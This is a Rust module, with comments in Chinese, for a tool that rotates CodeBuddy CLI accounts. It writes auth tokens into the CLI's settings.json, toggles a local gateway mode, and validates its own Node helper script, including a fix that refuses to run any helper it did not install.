//! CodeBuddy CLI 账号轮换桥接。
//!
//! Windows 直接维护 `settings.json.env.CODEBUDDY_AUTH_TOKEN`，绕过 CLI
//! 执行 `apiKeyHelper` 时的路径兼容问题；macOS/Linux 继续使用 helper。
//! 两种模式都复用 buddy-switch 的 WorkBuddy 账号库，但保持独立的当前账号。

use serde_json::{json, Value};
use std::path::{Path, PathBuf};
use std::process::{Command, Output};

use crate::modules::account;
use crate::modules::config::{atomic_write, home_dir, now_ms};

const ROTATE_DIR: &str = ".codebuddy-rotate";
const STATE_FILE: &str = "state.json";
/// macOS/Linux 直接配置带 Node shebang 的 helper.cjs。旧 Windows helper
/// 常量只用于识别已发布版本，便于状态迁移和非 Windows 兼容测试。
const HELPER_FILE: &str = "helper.cjs";
const LOGIC_FILE: &str = "helper.cjs";
const LEGACY_HELPER_FILE: &str = "helper.sh";
const LEGACY_WINDOWS_HELPER_FILE: &str = "helper.cmd";
const SETTINGS_DIR: &str = ".codebuddy";
const SETTINGS_FILE: &str = "settings.json";
const CODEBUDDY_AUTH_TOKEN: &str = "CODEBUDDY_AUTH_TOKEN";
/// CLI 可能被指向的**本机网关**端口（WB 网关 / 统一网关）。
///
/// ★ 只认这两个（issue #109）。用户把 CLI 指向自建反代（别的端口）不算「网关模式」——
/// 那种情况下本工具写上游 token 也不会造成「上游 token 发到本机网关」。
const LOCAL_GATEWAY_PORTS: [u16; 2] = [57891, 57892];
/// 网关模式探测时看的第二个文件（文档 §3.5.1 给的另一种写法）。
const MODELS_FILE: &str = "models.json";
/// 网关模式写入的三个键（文档 §3.5.1）。
const CODEBUDDY_BASE_URL: &str = "CODEBUDDY_BASE_URL";
const CODEBUDDY_API_KEY: &str = "CODEBUDDY_API_KEY";
const CODEBUDDY_MODEL: &str = "CODEBUDDY_MODEL";
/// 顶层键：`apiKeyHelper`（macOS / Linux 的直连通道）。
const API_KEY_HELPER: &str = "apiKeyHelper";
const STANDARD_HELPER: &str = include_str!("../../../../scripts/codebuddy-cli-helper.cjs");

fn rotate_dir() -> PathBuf {
    home_dir().join(ROTATE_DIR)
}

fn state_path() -> PathBuf {
    rotate_dir().join(STATE_FILE)
}

fn settings_path() -> PathBuf {
    home_dir().join(SETTINGS_DIR).join(SETTINGS_FILE)
}

fn clean_bearer_token(token: &str) -> &str {
    let token = token.trim();
    if token == "Bearer" {
        return "";
    }
    token.strip_prefix("Bearer ").unwrap_or(token).trim()
}

fn settings_env_token(value: &Value) -> Option<&str> {
    value
        .get("env")
        .and_then(Value::as_object)
        .and_then(|env| env.get(CODEBUDDY_AUTH_TOKEN))
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|token| !token.is_empty())
}

fn process_env_token_present() -> bool {
    std::env::var_os(CODEBUDDY_AUTH_TOKEN)
        .is_some_and(|token| !token.to_string_lossy().trim().is_empty())
}

/// 这段文本是否是**指向本机网关**的 URL（回环主机 + 网关端口）。
fn is_local_gateway_url(raw: &str) -> bool {
    let lower = raw.trim().to_ascii_lowercase();
    if lower.is_empty() {
        return false;
    }
    ["127.0.0.1", "localhost", "[::1]"].iter().any(|host| {
        LOCAL_GATEWAY_PORTS
            .iter()
            .any(|port| lower.contains(&format!("{host}:{port}")))
    })
}

/// 在任意 JSON 结构里找第一个「指向本机网关」的字符串（递归，不依赖字段名）。
fn mentions_local_gateway(value: &Value) -> Option<String> {
    match value {
        Value::String(text) => is_local_gateway_url(text).then(|| text.clone()),
        Value::Array(items) => items.iter().find_map(mentions_local_gateway),
        Value::Object(map) => map.values().find_map(mentions_local_gateway),
        _ => None,
    }
}

/// CLI 是否已被指向**本机网关**（issue #109）。返回命中的那段 URL（诊断用）。
///
/// ## 为什么需要它
///
/// 本工具给 CLI 提供凭据有两条通道，**都往 `settings.json` 写**：
/// ①「接入 CodeBuddy CLI」/「自动轮换」写**上游 token**（直连上游）；
/// ② 用户按 `docs/guides/GATEWAY-CLIENT-INTEGRATION.md` §3.5.1 把
///    `CODEBUDDY_BASE_URL` 指向 `127.0.0.1:57891` + 网关 Key（走本机网关）。
///
/// 两者混用的结果是**最难查的那种**：CLI 把**上游登录凭据**发到本机网关 ⇒ 网关回 401
/// 「unauthorized」；而自动轮换每轮又会把 settings 重写一遍 ⇒ 表现为**时好时坏**，
/// 看起来正像「API 密钥无效」（#106 那类观感）。
///
/// ## 为什么整份递归扫，而不是按字段取
///
/// 文档给了两种写法：`env.CODEBUDDY_BASE_URL` 与 `~/.codebuddy/models.json`。
/// 后者是 CLI 自己的模型清单，本仓**没有取证过它的结构** —— 与其猜字段名，
/// 不如判「这个文件里出现了指向本机网关的 URL」。判据只需要这一个事实。
pub fn local_gateway_endpoint() -> Option<String> {
    let settings = read_json_file(&settings_path()).unwrap_or(Value::Null);
    if let Some(found) = settings.get("env").and_then(mentions_local_gateway) {
        return Some(found);
    }
    let models =
        read_json_file(&home_dir().join(SETTINGS_DIR).join(MODELS_FILE)).unwrap_or(Value::Null);
    mentions_local_gateway(&models)
}

/// 把 CLI 切到**本机网关**模式（issue #109 §PR-2）。
///
/// 写 `CODEBUDDY_BASE_URL` / `CODEBUDDY_API_KEY`（可选 `CODEBUDDY_MODEL`），并
/// **清掉**上游凭据 —— `CODEBUDDY_AUTH_TOKEN` 与顶层 `apiKeyHelper`。
///
/// ## 为什么必须清掉那两项
///
/// 它们是「直连上游」通道的凭据。与网关 Key 并存时「谁生效」取决于 CLI 内部优先级，
/// 但无论哪种结果都是**两条通道混用** —— 正是 [`ensure_not_gateway_mode`] 在拦的故障
/// （上游 token 发到本机网关 ⇒ 401，且轮换每轮重写 ⇒ 时好时坏）。
///
/// ## 为什么写完要**回读校验**
///
/// 这里动的是用户级配置文件，写坏了的症状是「CLI 直接登不上」，而用户不会想到
/// 是本工具改的。回读确认三件事：token 真的没了、helper 真的没了、Key 真的写进去了。
///
/// 其它 `env` 键（`HTTPS_PROXY` 之类）**保留** —— 与 `write_settings_env_token`
/// 的既有纪律一致。
pub fn enable_gateway_mode(
    base_url: &str,
    api_key: &str,
    model: Option<&str>,
) -> Result<Value, String> {
    let base_url = base_url.trim().trim_end_matches('/');
    if !is_local_gateway_url(base_url) {
        return Err(auth_config_error(
            "参数阶段",
            &format!("`{base_url}` 不是本机网关地址（只接受回环主机 + 57891/57892 端口）"),
        ));
    }
    let api_key = api_key.trim();
    if api_key.is_empty() {
        return Err(auth_config_error("参数阶段", "网关 Key 为空"));
    }
    let model = model.map(str::trim).filter(|value| !value.is_empty());

    let settings = settings_path();
    let previous = std::fs::read_to_string(&settings).ok();
    let mut value: Value = previous
        .as_deref()
        .and_then(|text| serde_json::from_str(text).ok())
        .unwrap_or_else(|| json!({}));
    let object = value
        .as_object_mut()
        .ok_or_else(|| auth_config_error("配置阶段", "CodeBuddy settings.json 顶层不是对象"))?;

    // ① 清掉直连通道的两份凭据。
    object.remove(API_KEY_HELPER);
    let env = object
        .entry("env")
        .or_insert_with(|| json!({}))
        .as_object_mut()
        .ok_or_else(|| {
            auth_config_error("配置阶段", "CodeBuddy settings.json 的 env 字段不是对象")
        })?;
    env.remove(CODEBUDDY_AUTH_TOKEN);

    // ② 写网关模式的三个键（`model` 为空则删掉旧值，不留下"上一把模型"）。
    env.insert(CODEBUDDY_BASE_URL.to_string(), json!(base_url));
    env.insert(CODEBUDDY_API_KEY.to_string(), json!(api_key));
    match model {
        Some(model) => {
            env.insert(CODEBUDDY_MODEL.to_string(), json!(model));
        }
        None => {
            env.remove(CODEBUDDY_MODEL);
        }
    }

    persist_settings_at(&settings, &value)?;

    // ③ 回读校验（不信自己写对了）。
    let written = read_json_file(&settings)
        .ok_or_else(|| auth_config_error("校验阶段", "写入后读不回 settings.json"))?;
    if settings_env_token(&written).is_some() {
        return Err(auth_config_error(
            "校验阶段",
            "清理 CODEBUDDY_AUTH_TOKEN 失败：settings.json 里仍有上游登录凭据",
        ));
    }
    if written.get(API_KEY_HELPER).is_some() {
        return Err(auth_config_error(
            "校验阶段",
            "清理 apiKeyHelper 失败：settings.json 里仍有 apiKeyHelper",
        ));
    }
    let written_env = written.get("env").and_then(Value::as_object);
    if written_env
        .and_then(|env| env.get(CODEBUDDY_API_KEY))
        .and_then(Value::as_str)
        != Some(api_key)
    {
        return Err(auth_config_error(
            "校验阶段",
            "CODEBUDDY_API_KEY 未写入 settings.json",
        ));
    }

    Ok(json!({
        "ok": true,
        "baseUrl": base_url,
        "model": model,
        // 回读一次，把「此刻的判定」一起返回 —— 调用方不必再猜是否生效。
        "gatewayMode": local_gateway_endpoint(),
    }))
}

/// 从网关模式切回直连（issue #109 §PR-2 的另一半）。
///
/// 只做一件事：**删掉三个网关 env**（`BASE_URL` / `API_KEY` / `MODEL`）。
/// **不动上游凭据** —— 那是 `install_helper` / `set_active_account` 的职责
/// （它们有「哪个账号、哪份 token」的上下文，这里没有）。
///
/// ## 为什么需要它（不做就是死路）
///
/// PR #114 的护栏会在「CLI 已指向网关」时拒绝 `install_env_auth` —— 那是对的，
/// 否则又回到混用。但如果没有这条反向通道，用户切到网关后就**再也回不来**
/// （手工删 env 才算）。
///
/// ## `models.json` 里的网关地址不自动清
///
/// 本工具只写过 `settings.json` 的 `env`，**从没写过** `models.json`（那是用户
/// 手改或另一套工具写的）。所以发现它仍指向网关时：**不删**，返回 `warning`
/// 让用户自己处理 —— 删别人的配置比留一条警告危险得多。
pub fn disable_gateway_mode() -> Result<Value, String> {
    let settings = settings_path();
    let Some(mut value) = read_json_file(&settings) else {
        /* 没有 settings ⇒ 本来就不是网关模式，幂等返回。 */
        return Ok(json!({ "ok": true, "changed": false, "gatewayMode": null }));
    };
    let object = value
        .as_object_mut()
        .ok_or_else(|| auth_config_error("配置阶段", "CodeBuddy settings.json 顶层不是对象"))?;

    let mut removed = 0usize;
    if let Some(env) = object.get_mut("env").and_then(Value::as_object_mut) {
        for key in [CODEBUDDY_BASE_URL, CODEBUDDY_API_KEY, CODEBUDDY_MODEL] {
            if env.remove(key).is_some() {
                removed += 1;
            }
        }
    }
    if removed == 0 {
        return Ok(
            json!({ "ok": true, "changed": false, "gatewayMode": local_gateway_endpoint() }),
        );
    }

    persist_settings_at(&settings, &value)?;

    /* 回读：`env` 里必须已经不剩网关键。剩下的命中只可能来自 `models.json`。 */
    let written = read_json_file(&settings).unwrap_or(Value::Null);
    let env_still_has_gateway = written
        .get("env")
        .and_then(Value::as_object)
        .map(|env| {
            [CODEBUDDY_BASE_URL, CODEBUDDY_API_KEY]
                .iter()
                .any(|key| env.contains_key(*key))
        })
        .unwrap_or(false);
    if env_still_has_gateway {
        return Err(auth_config_error(
            "校验阶段",
            "清理网关配置失败：settings.json 的 env 里仍有 CODEBUDDY_BASE_URL / CODEBUDDY_API_KEY",
        ));
    }

    let remaining = local_gateway_endpoint();
    Ok(json!({
        "ok": true,
        "changed": true,
        "removed": removed,
        "gatewayMode": remaining,
        /* 非空 = 命中来自 `models.json`（本工具没写过它，交给用户处理）。 */
        "warning": remaining.map(|url| format!(
            "settings.json 已清理，但 models.json 里仍指向本机网关（{url}）—— 本工具没有写过那个文件，请手工删除后重试"
        )),
    }))
}

/// 写入口的**统一守卫**：CLI 已走本机网关时，不要再用上游 token 覆盖它的凭据。
///
/// 文案刻意把「为什么」和「怎么办」都写全 —— 这条错误出现在用户主动点击的操作上，
/// 只说「互斥」等于让人自己猜。
fn ensure_not_gateway_mode(stage: &str) -> Result<(), String> {
    if let Some(endpoint) = local_gateway_endpoint() {
        return Err(format!(
            "{stage}：检测到 CodeBuddy CLI 已指向本机网关（{endpoint}）。\
             网关模式与「接入 CLI / 自动轮换」互斥：两者都往 settings.json 提供凭据，\
             混用会让 CLI 把**上游登录凭据**发到本机网关（网关回 401，而轮换每轮又重写一次 ⇒ 时好时坏）。\
             请二选一：要么把 CLI 的网关地址改回直连上游，要么停用本工具的 CLI 集成（选号交给网关）。"
        ));
    }
    Ok(())
}

fn ensure_no_process_env_override() -> Result<(), String> {
    if process_env_token_present() {
        return Err(auth_config_error(
            "环境阶段",
            "检测到进程环境变量 CODEBUDDY_AUTH_TOKEN；它会覆盖 settings.json，请先删除该用户或系统环境变量并重启应用与 CodeBuddy CLI",
        ));
    }
    Ok(())
}

fn write_settings_env_token(value: &mut Value, token: &str) -> Result<(), String> {
    let object = value
        .as_object_mut()
        .ok_or_else(|| "CodeBuddy settings.json 顶层不是对象".to_string())?;
    let env = object.entry("env").or_insert_with(|| json!({}));
    let env = env
        .as_object_mut()
        .ok_or_else(|| "CodeBuddy settings.json 的 env 字段不是对象".to_string())?;
    env.insert(CODEBUDDY_AUTH_TOKEN.to_string(), json!(token));
    Ok(())
}

fn persist_settings_at(settings: &Path, value: &Value) -> Result<(), String> {
    let content = serde_json::to_string_pretty(value)
        .map_err(|_| auth_config_error("配置阶段", "无法生成 CodeBuddy settings.json"))?;
    if let Some(parent) = settings.parent() {
        std::fs::create_dir_all(parent).map_err(|_| {
            auth_config_error(
                "配置阶段",
                "无法创建 CodeBuddy 配置目录，请检查用户目录权限",
            )
        })?;
    }
    atomic_write(settings, &content).map_err(|_| {
        auth_config_error(
            "配置阶段",
            "无法写入 CodeBuddy settings.json，请检查文件权限",
        )
    })
}

fn validate_persisted_env_token_at(settings: &PathBuf, expected_token: &str) -> Result<(), String> {
    let persisted = read_json_file(settings).ok_or_else(|| {
        auth_config_error("配置阶段", "写入后无法重新读取 CodeBuddy settings.json")
    })?;
    if settings_env_token(&persisted).map(clean_bearer_token)
        != Some(clean_bearer_token(expected_token))
    {
        return Err(auth_config_error(
            "配置阶段",
            "写入后的认证信息与所选账号不一致",
        ));
    }
    Ok(())
}

fn prepare_settings_env_update(
    settings: &PathBuf,
    token: &str,
) -> Result<(Option<String>, Value), String> {
    let previous = std::fs::read_to_string(settings).ok();
    let mut value = previous
        .as_deref()
        .map(serde_json::from_str)
        .transpose()
        .map_err(|_| "CodeBuddy settings.json 不是有效 JSON")?
        .unwrap_or_else(|| json!({}));
    write_settings_env_token(&mut value, clean_bearer_token(token))?;
    Ok((previous, value))
}

fn commit_settings_env_update(
    settings: &PathBuf,
    previous: Option<&str>,
    value: &Value,
    expected_token: &str,
) -> Result<(), String> {
    if let Err(error) = persist_settings_at(settings, value)
        .and_then(|_| validate_persisted_env_token_at(settings, expected_token))
    {
        restore_file(settings, previous);
        return Err(error);
    }
    Ok(())
}

fn read_json_file(path: &PathBuf) -> Option<Value> {
    let text = std::fs::read_to_string(path).ok()?;
    serde_json::from_str(&text).ok()
}

fn helper_command() -> Option<String> {
    read_json_file(&settings_path())
        .and_then(|settings| {
            settings
                .get("apiKeyHelper")
                .and_then(|value| value.as_str())
                .map(str::to_string)
        })
        .map(|path| path.trim().to_string())
        .filter(|path| !path.is_empty())
}

/// `apiKeyHelper` 在 CodeBuddy 2.138.0 中先作为文件路径解析；
/// 这里只识别单一路径，并保留旧 `.cmd` / `.sh` helper 的升级通道。
fn command_path(command: &str) -> Option<PathBuf> {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return None;
    }
    // 只把单一路径视为项目 helper；不解析或接管用户的其他 shell 命令。
    // Windows 绝对路径可能含空格；CodeBuddy 2.138.0 会先将路径解析为
    // workdir 绝对路径，再交给 shell，所以不能在设置里额外包引号。
    let windows_absolute = trimmed.len() >= 3
        && trimmed.as_bytes()[0].is_ascii_alphabetic()
        && trimmed.as_bytes()[1] == b':'
        && matches!(trimmed.as_bytes()[2], b'\\' | b'/');
    if trimmed.starts_with('\'')
        || trimmed.starts_with('"')
        || (!windows_absolute && trimmed.chars().any(char::is_whitespace))
    {
        return None;
    }
    Some(PathBuf::from(trimmed))
}

fn helper_path() -> Option<PathBuf> {
    helper_command().and_then(|command| command_path(&command))
}

fn helper_is_configured() -> bool {
    helper_path().map(|path| path.is_file()).unwrap_or(false)
}

fn helper_migration_required() -> bool {
    let Some(path) = helper_path() else {
        return false;
    };
    is_legacy_helper_path(&path, &rotate_dir(), cfg!(windows))
}

fn is_legacy_helper_path(path: &Path, directory: &Path, windows: bool) -> bool {
    same_path(path, &directory.join(LEGACY_WINDOWS_HELPER_FILE), windows)
        || same_path(path, &directory.join(LEGACY_HELPER_FILE), windows)
}

fn helper_is_current() -> bool {
    let Some(path) = helper_path() else {
        return false;
    };
    path.is_file()
        && same_path(&path, &rotate_dir().join(HELPER_FILE), cfg!(windows))
        && helper_supports_account_ids()
}

fn helper_supports_account_ids() -> bool {
    // 升级前 Windows 可能仍配置 `.cmd` 跳板，因此同时检查实际
    // helper.cjs；新安装会直接指向 helper.cjs。
    let configured = helper_path().and_then(|path| std::fs::read_to_string(path).ok());
    let logic = std::fs::read_to_string(rotate_dir().join(LOGIC_FILE)).ok();
    configured
        .into_iter()
        .chain(logic)
        .any(|source| source.contains("activeAccountId"))
}

fn comparable_path(path: &Path, windows: bool) -> String {
    let value = path.to_string_lossy().replace('\\', "/");
    if windows {
        value.to_ascii_lowercase()
    } else {
        value
    }
}

fn same_path(left: &Path, right: &Path, windows: bool) -> bool {
    if let (Ok(left), Ok(right)) = (std::fs::canonicalize(left), std::fs::canonicalize(right)) {
        return comparable_path(&left, windows) == comparable_path(&right, windows);
    }
    comparable_path(left, windows) == comparable_path(right, windows)
}

#[cfg(any(windows, test))]
fn select_windows_configured_path(
    path: &Path,
    short_path: Option<PathBuf>,
) -> Result<PathBuf, String> {
    if path_is_posix_eval_safe(path) {
        return Ok(path.to_path_buf());
    }
    short_path
        .filter(|candidate| path_is_posix_eval_safe(candidate))
        .ok_or_else(|| {
            helper_validation_error(
                "配置阶段",
                "helper 路径含有 shell 不安全字符，且 Windows 无法生成可供 CodeBuddy 2.138.0 执行的短路径",
            )
        })
}

#[cfg(any(windows, test))]
fn path_is_posix_eval_safe(path: &Path) -> bool {
    !path.to_string_lossy().chars().any(|character| {
        character.is_whitespace()
            || matches!(
                character,
                '&' | '|'
                    | ';'
                    | '\''
                    | '"'
                    | '`'
                    | '$'
                    | '('
                    | ')'
                    | '<'
                    | '>'
                    | '!'
                    | '*'
                    | '?'
                    | '['
                    | ']'
                    | '{'
                    | '}'
            )
    })
}

#[cfg(windows)]
fn windows_short_path(path: &Path) -> Option<PathBuf> {
    use std::os::windows::ffi::{OsStrExt, OsStringExt};

    #[link(name = "kernel32")]
    extern "system" {
        fn GetShortPathNameW(long_path: *const u16, short_path: *mut u16, buffer_len: u32) -> u32;
    }

    let input: Vec<u16> = path.as_os_str().encode_wide().chain(Some(0)).collect();
    let required = unsafe { GetShortPathNameW(input.as_ptr(), std::ptr::null_mut(), 0) };
    if required == 0 {
        return None;
    }
    let mut output = vec![0_u16; required as usize + 1];
    let written =
        unsafe { GetShortPathNameW(input.as_ptr(), output.as_mut_ptr(), output.len() as u32) };
    if written == 0 || written as usize >= output.len() {
        return None;
    }
    output.truncate(written as usize);
    Some(PathBuf::from(std::ffi::OsString::from_wide(&output)))
}

#[cfg(windows)]
fn configured_helper_path(path: &Path) -> Result<PathBuf, String> {
    select_windows_configured_path(path, windows_short_path(path))
}

#[cfg(not(windows))]
fn configured_helper_path(path: &Path) -> Result<PathBuf, String> {
    Ok(path.to_path_buf())
}

fn restore_file(path: &Path, previous: Option<&str>) {
    if let Some(previous) = previous {
        let _ = atomic_write(path, previous);
    } else {
        let _ = std::fs::remove_file(path);
    }
}

fn helper_validation_error(stage: &str, cause: &str) -> String {
    #[cfg(windows)]
    let hint = "请确认 Git Bash 和 Node.js 可用，然后重试；如仍失败，请查看 CodeBuddy CLI 日志";
    #[cfg(not(windows))]
    let hint = "请确认 Node.js 可用，然后重试；如仍失败，请查看 CodeBuddy CLI 日志";
    format!("CodeBuddy CLI helper 验证失败（{stage}）：{cause}。{hint}")
}

fn auth_config_error(stage: &str, cause: &str) -> String {
    format!("CodeBuddy CLI 认证配置失败（{stage}）：{cause}")
}

fn validate_helper_output(output: &Output, expected_token: &str) -> Result<(), String> {
    validate_helper_result(
        output.status.success(),
        output.status.code(),
        &output.stdout,
        expected_token,
    )
}

fn validate_helper_result(
    success: bool,
    exit_code: Option<i32>,
    stdout: &[u8],
    expected_token: &str,
) -> Result<(), String> {
    if !success {
        let code = exit_code
            .map(|value| value.to_string())
            .unwrap_or_else(|| "未知".to_string());
        return Err(helper_validation_error(
            "执行阶段",
            &format!("helper 退出码为 {code}"),
        ));
    }
    let stdout = String::from_utf8_lossy(stdout);
    if stdout.trim().is_empty() {
        return Err(helper_validation_error("输出阶段", "helper 未返回认证结果"));
    }
    if stdout.trim() != format!("Bearer {expected_token}") {
        return Err(helper_validation_error(
            "输出阶段",
            "helper 返回的认证结果与所选账号不一致",
        ));
    }
    Ok(())
}

#[cfg(any(target_os = "macos", test))]
fn node_path_from_shell_output(stdout: &[u8]) -> Option<PathBuf> {
    String::from_utf8_lossy(stdout)
        .lines()
        .rev()
        .find_map(|line| {
            let path = PathBuf::from(line.trim());
            (path.is_absolute() && path.file_name().is_some_and(|name| name == "node"))
                .then_some(path)
        })
}

#[cfg(target_os = "macos")]
fn macos_node_candidates() -> Vec<PathBuf> {
    let mut candidates = vec![
        PathBuf::from("node"),
        PathBuf::from("/opt/homebrew/bin/node"),
        PathBuf::from("/usr/local/bin/node"),
    ];
    // Finder/LaunchServices 不会继承终端（尤其是 nvm）注入的 PATH。
    // 这里只让用户的登录 shell 定位 node，helper 本身仍由 Rust 直接执行，
    // 避免 .zshrc 的欢迎语等输出污染 helper 的 stdout。
    if let Ok(output) = Command::new("/bin/zsh")
        .args(["-lic", "command -v node"])
        .output()
    {
        if let Some(path) = node_path_from_shell_output(&output.stdout) {
            if !candidates.contains(&path) {
                candidates.push(path);
            }
        }
    }
    candidates
}

#[cfg(windows)]
fn windows_shell_candidates() -> Vec<PathBuf> {
    use std::os::windows::process::CommandExt;

    let mut candidates = Vec::new();
    if let Some(path) = std::env::var_os("CODEBUDDY_CODE_GIT_BASH_PATH") {
        candidates.push(PathBuf::from(path));
    }
    for variable in ["ProgramFiles", "ProgramFiles(x86)"] {
        if let Some(root) = std::env::var_os(variable) {
            candidates.push(PathBuf::from(&root).join("Git/bin/bash.exe"));
            candidates.push(PathBuf::from(root).join("Git/usr/bin/bash.exe"));
        }
    }
    if let Some(root) = std::env::var_os("LOCALAPPDATA") {
        candidates.push(PathBuf::from(root).join("Programs/Git/bin/bash.exe"));
    }
    let mut where_git = Command::new("where.exe");
    where_git.creation_flags(0x0800_0000);
    if let Ok(output) = where_git.arg("git.exe").output() {
        for line in String::from_utf8_lossy(&output.stdout).lines() {
            let git = PathBuf::from(line.trim());
            if let Some(cmd_dir) = git.parent() {
                if let Some(git_root) = cmd_dir.parent() {
                    candidates.push(git_root.join("bin/bash.exe"));
                    candidates.push(git_root.join("usr/bin/bash.exe"));
                }
            }
        }
    }
    // 最后才使用 PATH 里的裸 bash.exe，避免优先命中 System32/WSL
    // launcher；前面的候选顺序与 CodeBuddy 2.138.0 的 Git Bash 发现逻辑一致。
    candidates.push(PathBuf::from("bash.exe"));
    candidates
}

fn run_helper_command(command: &str) -> Result<Output, String> {
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;

        // 与 CodeBuddy 2.138.0 `normalizeWindowsCommandForPosixEval` 保持一致：
        // 在 Git Bash eval 前把 Windows 路径分隔符转为 `/`。
        let command = command.replace('\\', "/");
        for shell in windows_shell_candidates() {
            let mut process = Command::new(shell);
            process.creation_flags(0x0800_0000);
            match process.arg("-c").arg(&command).output() {
                Ok(output) => return Ok(output),
                Err(error) if error.kind() == std::io::ErrorKind::NotFound => continue,
                Err(_) => {
                    return Err(helper_validation_error(
                        "启动阶段",
                        "无法启动 Git Bash shell",
                    ))
                }
            }
        }
        Err(helper_validation_error(
            "启动阶段",
            "未找到 Git Bash bash.exe",
        ))
    }
    #[cfg(target_os = "macos")]
    {
        for node in macos_node_candidates() {
            match Command::new(node).arg(command).output() {
                Ok(output) => return Ok(output),
                Err(error) if error.kind() == std::io::ErrorKind::NotFound => continue,
                Err(_) => {
                    return Err(helper_validation_error(
                        "启动阶段",
                        "无法使用 Node.js 执行 helper",
                    ))
                }
            }
        }
        Err(helper_validation_error(
            "启动阶段",
            "未找到可用的 Node.js；如通过 nvm 安装，请确认登录 shell 能执行 node",
        ))
    }
    #[cfg(all(not(windows), not(target_os = "macos")))]
    {
        Command::new("/bin/sh")
            .arg("-c")
            .arg(command)
            .output()
            .map_err(|_| helper_validation_error("启动阶段", "无法启动 /bin/sh"))
    }
}

fn account_token(account: &Value) -> Result<&str, String> {
    account
        .get("access_token")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|token| !token.is_empty())
        .ok_or_else(|| {
            auth_config_error(
                "账号阶段",
                "所选账号没有可用的认证信息，请先重新登录或换取新凭据",
            )
        })
}

fn settings_account_token(account: &Value) -> Result<&str, String> {
    let token = clean_bearer_token(account_token(account)?);
    if token.is_empty() {
        return Err(auth_config_error(
            "账号阶段",
            "所选账号没有可用的认证信息，请先重新登录或换取新凭据",
        ));
    }
    Ok(token)
}

/// `apiKeyHelper` 是否指向**本工具自己安装的** helper。
///
/// 判据复用安装路径的同一套（[`command_path`] + [`same_path`] + legacy 三个名字），
/// 不另造白名单 —— 两处判据分家就会重新出现「安装时拦住、执行时放行」。
fn helper_is_ours(command: &str) -> bool {
    let Some(path) = command_path(command) else {
        return false;
    };
    let dir = rotate_dir();
    same_path(&path, &dir.join(HELPER_FILE), cfg!(windows))
        || is_legacy_helper_path(&path, &dir, cfg!(windows))
}

fn validate_helper_for_account(command: &str, account: &Value) -> Result<(), String> {
    // ★★ 安全审计 P2-15：**执行前必须先确认这条命令是我们自己装的**。
    //
    // `apiKeyHelper` 是 `~/.codebuddy/settings.json` 里的一个普通字符串，而这条路径
    // 会把它交给 `bash -c` / `sh -c` / `node` **解释执行**。安装路径
    // （`install_helper`）本来就有「必须是我们的 helper，否则拒绝替换」的守卫，
    // 但**每次切换的验证路径没有** —— 于是「能写那个配置文件」就等于
    // 「能让本工具执行任意命令」（另一个工具、一个恶意 npm 包、一次「复制别人的配置」）。
    //
    // 修法不是「加个黑名单」，而是**默认不执行**：不是我们的 helper 就跳过验证并说明原因。
    // 这与 `command_path` 的既有哲学一致（「不解析或接管用户的其他 shell 命令」）。
    if !helper_is_ours(command) {
        return Err(helper_validation_error(
            "安全校验",
            "apiKeyHelper 指向的不是本工具安装的 helper，已拒绝执行该命令；\
             请在本页点「接入 CodeBuddy CLI」重新安装后再试",
        ));
    }
    let token = account_token(account)?;
    let output = run_helper_command(command)?;
    validate_helper_output(&output, token)
}

fn load_state() -> Value {
    read_json_file(&state_path())
        .filter(Value::is_object)
        .unwrap_or_else(|| json!({}))
}

fn account_index(accounts: &[Value], account_id: &str) -> Option<(usize, String)> {
    accounts.iter().enumerate().find_map(|(index, account)| {
        let matches = account.get("id").and_then(Value::as_str) == Some(account_id)
            || account.get("uid").and_then(Value::as_str) == Some(account_id);
        if !matches {
            return None;
        }
        let canonical_id = account
            .get("id")
            .and_then(Value::as_str)
            .map(str::to_string)
            .unwrap_or_else(|| account_id.to_string());
        Some((index, canonical_id))
    })
}

fn state_account_index(state: &Value, accounts: &[Value]) -> Option<(usize, String)> {
    if accounts.is_empty() {
        return None;
    }
    if let Some(active_id) = state.get("activeAccountId").and_then(Value::as_str) {
        if let Some(found) = account_index(accounts, active_id) {
            return Some(found);
        }
    }

    let index = state
        .get("active")
        .and_then(Value::as_i64)
        .unwrap_or(0)
        .rem_euclid(accounts.len() as i64) as usize;
    let account = accounts.get(index)?;
    let id = account.get("id").and_then(Value::as_str)?.to_string();
    Some((index, id))
}

fn account_index_by_token(accounts: &[Value], token: &str) -> Option<(usize, String)> {
    let expected = clean_bearer_token(token);
    if expected.is_empty() {
        return None;
    }
    accounts.iter().enumerate().find_map(|(index, account)| {
        let actual = account
            .get("access_token")
            .and_then(Value::as_str)
            .map(clean_bearer_token)?;
        if actual != expected {
            return None;
        }
        let id = account.get("id").and_then(Value::as_str)?.to_string();
        Some((index, id))
    })
}

/// Windows 静态认证下，把当前 CLI 账号刷新后的 token 同步到 settings。
/// 仅当 settings 当前 token 能匹配该账号（或状态明确指向该账号）时写入，
/// 避免后台刷新覆盖用户刚刚手动选择的其他账号；失败只返回脱敏错误。
pub fn sync_windows_env_for_account(
    account_value: &Value,
    previous_access_token: Option<&str>,
) -> Result<bool, String> {
    if !cfg!(windows) {
        return Ok(false);
    }
    // ★ issue #109 §PR-1：这是**后台旁路**（刷新后顺带同步 token）⇒ 网关模式下
    //   静默跳过而不是报错 —— 报错会让每次刷新都在界面上冒一条失败，而这里本来就
    //   不该动 settings（那是网关 Key）。
    if local_gateway_endpoint().is_some() {
        return Ok(false);
    }
    ensure_no_process_env_override()?;
    let settings = settings_path();
    let Some(current_settings) = read_json_file(&settings) else {
        return Ok(false);
    };
    let Some(current_token) = settings_env_token(&current_settings) else {
        return Ok(false);
    };
    let accounts = account::load_accounts();
    let state = load_state();
    let Some((_, active_id)) = state_account_index(&state, &accounts) else {
        return Ok(false);
    };
    let account_id = account_value.get("id").and_then(Value::as_str);
    if account_id != Some(active_id.as_str()) {
        return Ok(false);
    }
    let Some(updated_token) = account_value.get("access_token").and_then(Value::as_str) else {
        return Ok(false);
    };
    // settings 必须仍是刷新前 token（或已同步的新 token）；否则视为用户已切换/手工修改。
    let current = clean_bearer_token(current_token);
    let previous_matches = previous_access_token
        .map(clean_bearer_token)
        .is_some_and(|token| token == current);
    let already_synced = clean_bearer_token(updated_token) == current;
    if !previous_matches && !already_synced {
        return Ok(false);
    }
    if already_synced {
        return Ok(true);
    }
    let (previous, value) = prepare_settings_env_update(&settings, updated_token)?;
    commit_settings_env_update(&settings, previous.as_deref(), &value, updated_token)?;
    Ok(true)
}

/// 返回脱敏的 CLI 轮换状态，不返回 token 或 helper 内容。
